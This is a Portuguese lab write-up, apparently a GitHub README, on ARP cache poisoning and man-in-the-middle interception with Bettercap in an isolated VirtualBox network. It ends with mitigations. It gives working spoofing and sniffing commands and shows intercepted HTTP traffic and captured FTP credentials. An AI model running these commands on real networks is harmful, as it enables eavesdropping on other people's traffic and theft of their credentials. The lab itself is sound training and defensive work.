# Lab: ARP Spoofing / Cache Poisoning e MitM com Bettercap

## Objetivo
Simular um ataque de envenenamento de cache ARP (ARP Spoofing/Poisoning) em ambiente isolado, posicionar o Kali Linux como Man-in-the-Middle (MitM) entre duas máquinas da rede local e interceptar tráfego HTTP e credenciais FTP em texto claro.

## Cenário e Topologia
Rede isolada no VirtualBox (Host-Only): `192.168.100.0/24`

| Máquina | IP | Função |
|---|---|---|
| Kali Linux | 192.168.100.101 | Atacante (MitM) |
| Windows Target | 192.168.100.103 | Vítima 1 |
| Metasploitable 2 | 192.168.100.104 | Vítima 2 / Servidor HTTP e FTP |

MAC do Kali utilizado no envenenamento: `08:00:27:aa:bb:cc`

## Ferramentas
- VirtualBox (rede Host-Only)
- Kali Linux
- Bettercap
- Wireshark (análise complementar)
- Windows Target e Metasploitable 2 como vítimas

## Passo a Passo
1. Habilitar IP Forwarding no Kali para permitir o repasse do tráfego interceptado:
   ```bash
   sudo sysctl -w net.ipv4.ip_forward=1
   ```
2. Iniciar o Bettercap na interface da rede do lab:
   ```bash
   sudo bettercap -iface eth0
   ```
3. Descobrir os hosts ativos na rede:
   ```text
   net.probe on
   net.show
   ```
4. Configurar o ARP Spoofing para os dois alvos internos, com envenenamento nos dois sentidos e suporte a conversas internas (sem gateway):
   ```text
   set arp.spoof.targets 192.168.100.103,192.168.100.104
   set arp.spoof.internal true
   set arp.spoof.fullduplex true
   arp.spoof on
   net.sniff on
   ```

## Evidências
1. **Tabela ARP do Windows envenenada (`arp -a`)**: os IPs internos passaram a apontar para o MAC do Kali (`08-00-27-aa-bb-cc`), confirmando que o tráfego passou a ser encaminhado pelo atacante.
2. **Interceptação HTTP**: ao acessar `http://192.168.100.104` no Windows, o Bettercap exibiu em texto claro:
   - `GET 192.168.100.104/`
   - `200 OK` e também `404 Not Found` para `/favicon.ico`
   
   <img width="1234" height="420" alt="sniff_return" src="https://github.com/user-attachments/assets/de749ffd-a2c0-4cb7-8bf5-a462a1a463d5" />


3. **Interceptação FTP**: ao conectar via FTP no Metasploitable, o Bettercap capturou a autenticação em texto claro:
   - `USER msfadmin`
   - `PASS msfadmin`
     
   <img width="975" height="67" alt="ftp_return" src="https://github.com/user-attachments/assets/dc7af903-989f-4968-b5e8-9867bd0a9254" />


## Análise de Segurança
- O ARP não possui autenticação nativa; um host na mesma rede pode responder informando que seu MAC corresponde a outro IP.
- Com o cache ARP envenenado nos dois lados (full duplex), o Windows passou a enviar o tráfego destinado ao Metasploitable para o Kali, e vice-versa.
- Com IP Forwarding ativo, as conexões continuaram funcionando normalmente enquanto o tráfego era inspecionado — característica clássica do MitM.
- Protocolos em texto claro (HTTP e FTP) expõem requisições, respostas e credenciais a qualquer atacante posicionado no caminho.

## Mitigação
- **ARP estático** para hosts críticos e gateway.
- **Dynamic ARP Inspection (DAI)** combinado com **DHCP Snooping** em switches gerenciáveis.
- **Segmentação de rede** (VLANs) para reduzir o alcance do domínio de broadcast/ARP.
- **Monitoramento/IDS** para detectar mudanças suspeitas de MAC/ARP e respostas ARP duplicadas.
- **Criptografia e protocolos seguros**: substituir HTTP por HTTPS e FTP por SFTP/SSH.
- **Port Security** e controle de acesso à rede (802.1X/NAC).

## Conclusão
O laboratório demonstrou na prática como o envenenamento ARP permite posicionar um atacante no meio da comunicação entre dois hosts na mesma rede. A captura de HTTP e credenciais FTP em texto claro evidencia o impacto de combinar uma falha de Camada 2 (ARP) com protocolos de Camada 7 sem criptografia, reforçando a necessidade de segmentação, inspeção ARP e adoção de protocolos seguros.
